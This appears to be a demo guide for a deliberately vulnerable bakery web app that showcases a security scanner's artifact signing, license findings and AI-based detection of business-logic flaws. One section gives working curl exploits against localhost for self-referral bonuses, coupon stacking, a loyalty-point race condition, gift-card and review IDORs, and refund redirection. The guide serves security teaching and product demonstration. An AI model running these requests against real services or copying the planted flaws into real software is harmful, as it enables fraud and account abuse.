- 1 SBOM (CycloneDX JSON, versioned) — exported from Endor Labs, signed, and imported back
- 1 VEX document (versioned) — exported with `--with-vex`, signed alongside the SBOM

**Demo flow:**
1. **Trigger the workflow** — `gh workflow run sign-artifacts.yml` or push a `v*` tag
2. **Show the build stage** — all artifacts built and pushed to GHCR
3. **Show signing** — each artifact signed via `endorlabs/github-action/sign` using GitHub OIDC (keyless)
4. **Show verification** — downstream jobs verify each signature against the Endor Labs CA
5. **Show the summary** — step summary table shows sign/verify status for every artifact
6. **Show Endor Labs UI** — navigate to Inventory > Artifacts to see signed artifacts with provenance metadata
7. **Show the SBOM import** — the versioned SBOM is imported to the platform, linking findings to the build

**Talking point:** "This is what a secure software supply chain looks like. Every artifact is cryptographically signed at build time, verified before deployment, and the SBOM is version-tracked in the platform. If someone tampers with an image after it's built, verification fails. No cosign setup, no key management — Endor Labs handles the CA and short-lived certificates."

**Standalone verification:** `.github/workflows/verify-artifacts.yml` lets you verify any artifact on demand — paste the `registry/image@sha256:digest` reference and it checks the signature.

**Local demo script:** `scripts/sign-artifacts.sh` — sign and verify locally with `endorctl` for live demos.

### License Compliance

**Key Demo Story:** "GPL, LGPL, and non-standard licenses in a commercial application."

**Highlight findings:**
- `mysql-connector-java:8.0.28` — GPL-2.0 in a proprietary commercial app
- `libidn:1.15` — LGPL-3.0 copyleft
- `json:20210307` — JSON License ("shall be used for Good, not Evil") — legally ambiguous
- `jtds:1.3.1` — LGPL-2.1
- `highcharts@9.0.0` — CC BY-NC 3.0 (non-commercial only!) used in a commercial bakery
- `ag-grid-enterprise@27.0.0` — requires paid commercial license

### Advanced Business Logic Detection (AI SAST Differentiator)

**Key Demo Story:** "Beyond traditional SAST and basic business logic, AI SAST detects advanced financial fraud patterns, race conditions, and access control gaps across the loyalty, ordering, referral, and review subsystems. These 14 findings are impossible for rule-based tools to detect."

**Where to look:**
- `service/BusinessLogicService.java` — 11 vulnerable methods covering loyalty manipulation, coupon abuse, refund fraud, review tampering, and tier exploitation
- `controller/BusinessLogicController.java` — REST controller exposing all endpoints
- `service/OrderService.java` → `applyPromo()` — promo code reuse (no use-count decrement)
- `controller/OrderController.java` → `createOrder()` / `createCustomOrder()` — negative quantity and price override

**Example exploit demos:**

**1. Self-Referral Bonus Abuse:**
```bash
# User refers themselves — no check that referrer != referee
curl -X POST "http://localhost:8080/api/referral" \
  -H "Content-Type: application/json" \
  -d '{"referrerId": 3, "friendEmail": "sweetfan42@baileybakery.com"}'
# Result: User #3 gets referral bonus points for "referring" themselves
```

**2. Coupon Stacking / Compounding Discounts:**
```bash
# Apply multiple promo codes to the same order — each compounds the discount
curl -X POST "http://localhost:8080/api/orders/1/promos" \
  -H "Content-Type: application/json" \
  -d '{"promoCodes": ["WELCOME10", "HOLIDAY25", "WELCOME10"]}'
# Result: 10% off, then 25% off the discounted price, then 10% again
# $100 -> $90 -> $67.50 -> $60.75 (should reject duplicate + stacking)
```

**3. Race Condition — Loyalty Point Redemption:**
```bash
# Send concurrent redemption requests to overdraw loyalty balance
# User has 250 points, tries to redeem 200 twice simultaneously
curl -X POST "http://localhost:8080/api/loyalty/redeem" \
  -H "Content-Type: application/json" \
  -d '{"userId": 3, "points": 200}' &
curl -X POST "http://localhost:8080/api/loyalty/redeem" \
  -H "Content-Type: application/json" \
  -d '{"userId": 3, "points": 200}' &
wait
# Result: Both succeed — 400 points redeemed from a 250-point balance (TOCTOU race)
```

**4. Gift Card Transfer IDOR:**
```bash
# Transfer someone else's gift card without proving ownership
curl -X POST "http://localhost:8080/api/loyalty/transfer" \
  -H "Content-Type: application/json" \
  -d '{"giftCardId": 42, "toUserId": 3}'
# Result: Gift card #42 (owned by another user) transferred to attacker
```

**5. Expired Promo Code Acceptance:**
```bash
# Apply an expired promo code — expiration date is never checked
curl -X POST "http://localhost:8080/api/promo/validate" \
  -H "Content-Type: application/json" \
  -d '{"code": "SUMMER2024", "orderId": 1}'
# Result: Expired code accepted and discount applied
```

**6. Refund to Different Payment Method:**
```bash
# Original order paid by credit card, refund directed to a different account
curl -X POST "http://localhost:8080/api/orders/1/refund" \
  -H "Content-Type: application/json" \
  -d '{"refundMethod": "gift_card", "refundAccountId": "attacker-gc-999"}'
# Result: Refund goes to attacker's gift card instead of original payment method
```

**7. Review Manipulation (IDOR):**
```bash
# Edit someone else's review without ownership check
curl -X PUT "http://localhost:8080/api/reviews/1/edit" \
  -H "Content-Type: application/json" \
  -d '{"rating": 1, "content": "Terrible! Never buy from here."}'
# Result: Review #1 (written by another user) modified by attacker
```

**8. Bulk Order Discount Bypass:**
```bash
# Place a "bulk" order that should qualify for volume discount
# but the per-item calculation doesn't aggregate correctly
curl -X POST "http://localhost:8080/api/orders/bulk" \
  -H "Content-Type: application/json" \
  -d '{"items": [{"recipeId": 1, "quantity": 1}, {"recipeId": 1, "quantity": 1}, {"recipeId": 1, "quantity": 1}]}'
# Result: 3 separate line items of qty 1 — none qualifies for bulk discount
# vs. a single line of qty 3 that would. Splitting bypasses threshold.
```

**Talking points:**
- "These are real financial fraud patterns that cost e-commerce companies millions. The code is syntactically valid — it does math, queries databases, and returns responses. The vulnerabilities are in what the code *doesn't* check."
- "Rule-based tools cannot detect these because there's no dangerous function call, no tainted data flow to a sink. The flaw is the *absence* of a business rule: 'you can't refer yourself,' 'you can't stack coupons,' 'you can't redeem more points than you have.'"
- "AI SAST understands the business semantics: loyalty points are a finite resource, promo codes have usage limits, refunds should go back to the original payment method, and reviews belong to their authors."

---

## Demo Flow Cheat Sheet

### Quick 15-Minute Demo

1. **Open the app** → browse the menu, place an order (shows it's a real app)
2. **Click the lock icon** → reveal exploit panel
3. **SQL Injection (#1)** → "Here's what happens when user input goes directly into SQL"
4. **IDOR (#3)** → "And here's something Semgrep would completely miss — a missing auth check"
5. **Hardcoded Secrets (#10)** → "49 secrets found across 16 file types"
6. **Toggle each to Fixed** → "One-click remediation, the exploit is blocked"
7. **Show Endor Labs scan results** → map findings to what was just demoed

### Full 45-Minute Demo

1. **App walkthrough** (5 min) — browse menu, order, reviews, show it's realistic
2. **Exploit panel — SAST findings** (10 min) — SQL injection, XSS, path traversal, command injection, SSTI
3. **Exploit panel — Business logic** (10 min) — IDOR, mass assignment, negative quantity, promo stacking, price manipulation
4. **Advanced business logic** (5 min) — self-referral, coupon stacking, loyalty race condition, refund fraud, review IDOR, expired promos (use curl demos from the Advanced Business Logic section above)
5. **Exploit panel — Other categories** (5 min) — secrets, weak tokens, open redirect, missing auth
6. **Toggle all to Fixed** (2 min) — show every exploit blocked
7. **Cross-repo SAST** (5 min) — show how PlatformController → PlatformService → bailey-bakery-common creates 10 cross-repo vulns that single-repo scanners miss
8. **Endor Labs scan walkthrough** (8 min) — SCA reachability, AI SAST findings vs Semgrep, secrets, containers, CI/CD, AI governance, licenses
9. **Artifact signing** (3 min) — trigger `sign-artifacts.yml`, show build-sign-verify pipeline, show signed artifacts in Endor Labs UI with provenance
10. **Policy enforcement** (3 min) — show how findings can be enforced as CI/CD gates

### Key Talking Points Per Audience

**For CISOs:** Focus on #10 (secrets), #9 (missing auth), #7 (privilege escalation) — these are breach headlines.

**For AppSec Engineers:** Focus on #1 (SQLi), #3 (IDOR), #4 (promo stacking) — contrast what rule-based tools find vs AI SAST. Add the cross-repo SAST walkthrough to show how vulnerabilities span the shared library boundary.

**For Developers:** Focus on #7 (mass assignment), #8 (negative quantity), #14 (price manipulation) — these are "I'd write this code too" moments that build empathy.

**For Platform/DevOps:** Focus on container scanning, CI/CD findings, SCA reachability — these are their daily problems.
